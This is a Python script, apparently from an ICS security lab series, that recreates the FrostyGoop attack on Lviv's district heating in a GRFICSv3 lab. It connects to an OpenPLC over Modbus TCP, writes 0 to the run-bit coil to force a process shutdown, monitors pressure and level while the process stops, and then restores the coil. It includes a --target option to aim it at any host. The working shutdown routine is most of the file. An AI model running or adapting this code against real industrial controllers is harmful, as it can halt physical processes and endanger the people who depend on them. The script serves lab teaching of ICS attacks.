#!/usr/bin/env python3
"""
frostygoop_recreation.py - FrostyGoop-style brute-force shutdown (GRFICSv3).

Real-world FrostyGoop (BUSTLEBERM), Lviv, Jan 2024:
  Sent Modbus TCP commands directly to ENCO heating controllers — the
  devices that managed the physical district-heating process. It changed
  values AND made controllers report false readings. ~600 buildings lost
  heat for ~48 hours in sub-zero weather. There was no separate PLC layer
  it "tunneled past"; the ENCO controllers WERE the process controllers,
  and Modbus has no authentication, so it just spoke their protocol.

This recreation:
  GRFICSv3 centralizes actuator control in the OpenPLC PLC, so the
  brute-force kill here is the RUN BIT. Writing 0 to Coil 40 trips the
  PLC safe-state: purge valve opens, pressure bleeds down, process stops.
  That single write IS the whole attack — no setpoints, no output forcing.
  (Why not slam HR 100/103 too? Part 13d showed those are %QW outputs the
  PLC recomputes every scan — writes never stick, and you don't need them.)

WARNING: Writes to a live PLC. Run only in your own lab.

Usage:
    python3 frostygoop_recreation.py
    python3 frostygoop_recreation.py --duration 20
"""
import argparse
import sys
import time

from pymodbus.client import ModbusTcpClient

PLC_IP = "192.168.95.2"
PORT = 502
FULL_SCALE = 65535

RUN_BIT_COIL = 40    # run/stop bit — writing 0 trips the PLC safe-state

MONITOR_REGS = {
    106: ("valve_pos", 100, "%"),
    108: ("pressure", 3200, "kPa"),
    109: ("level", 100, "%"),
}


def eng(raw: int, scale: float) -> float:
    return (raw / FULL_SCALE) * scale


def main():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default=PLC_IP, help="PLC IP")
    ap.add_argument("--duration", type=int, default=20,
                    help="Seconds to hold shutdown (default: 20)")
    args = ap.parse_args()

    client = ModbusTcpClient(args.target, port=PORT, timeout=2)
    if not client.connect():
        print(f"[!] Cannot connect to {args.target}:{PORT}")
        return 1

    print("[+] Saving original state...")
    rc = client.read_coils(address=RUN_BIT_COIL, count=1, slave=1)
    orig_run = rc.bits[0] if not rc.isError() else True
    print(f"    Coil {RUN_BIT_COIL} (run bit): {'ON' if orig_run else 'OFF'}")

    print("\n[+] BASELINE:")
    for addr, (name, scale, unit) in MONITOR_REGS.items():
        ir = client.read_input_registers(address=addr, count=1, slave=1)
        if not ir.isError():
            print(f"    IR {addr} ({name}): "
                  f"{eng(ir.registers[0], scale):.1f} {unit}")

    ts = time.strftime("%H:%M:%S")
    print(f"\n[!] FROSTYGOOP ATTACK at {ts}: Coil {RUN_BIT_COIL} -> OFF")
    print("    (one Modbus coil write — that is the entire attack)")
    client.write_coil(address=RUN_BIT_COIL, value=False, slave=1)

    print(f"\n[+] Holding {args.duration}s — watching the process die...\n")
    for i in range(args.duration):
        time.sleep(1)
        parts = [f"T+{i+1:2d}s"]
        rc = client.read_coils(address=RUN_BIT_COIL, count=1, slave=1)
        run_now = rc.bits[0] if not rc.isError() else False
        parts.append(f"run={'ON' if run_now else 'OFF'}")
        for addr, (name, scale, unit) in MONITOR_REGS.items():
            ir = client.read_input_registers(address=addr, count=1, slave=1)
            if not ir.isError():
                parts.append(f"{name}={eng(ir.registers[0], scale):.1f}")
        print("    " + "  ".join(parts))

    ts = time.strftime("%H:%M:%S")
    print(f"\n[+] RESTORING at {ts}...")
    client.write_coil(address=RUN_BIT_COIL, value=orig_run, slave=1)
    print(f"    Coil {RUN_BIT_COIL} = {'ON' if orig_run else 'OFF'}")

    client.close()
    print("\n[+] Lab restored. One coil write was the whole attack.")
    print("    Lviv lesson: 600 buildings, 48 hours, detected by phone "
          "calls — no exploit, just Modbus.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
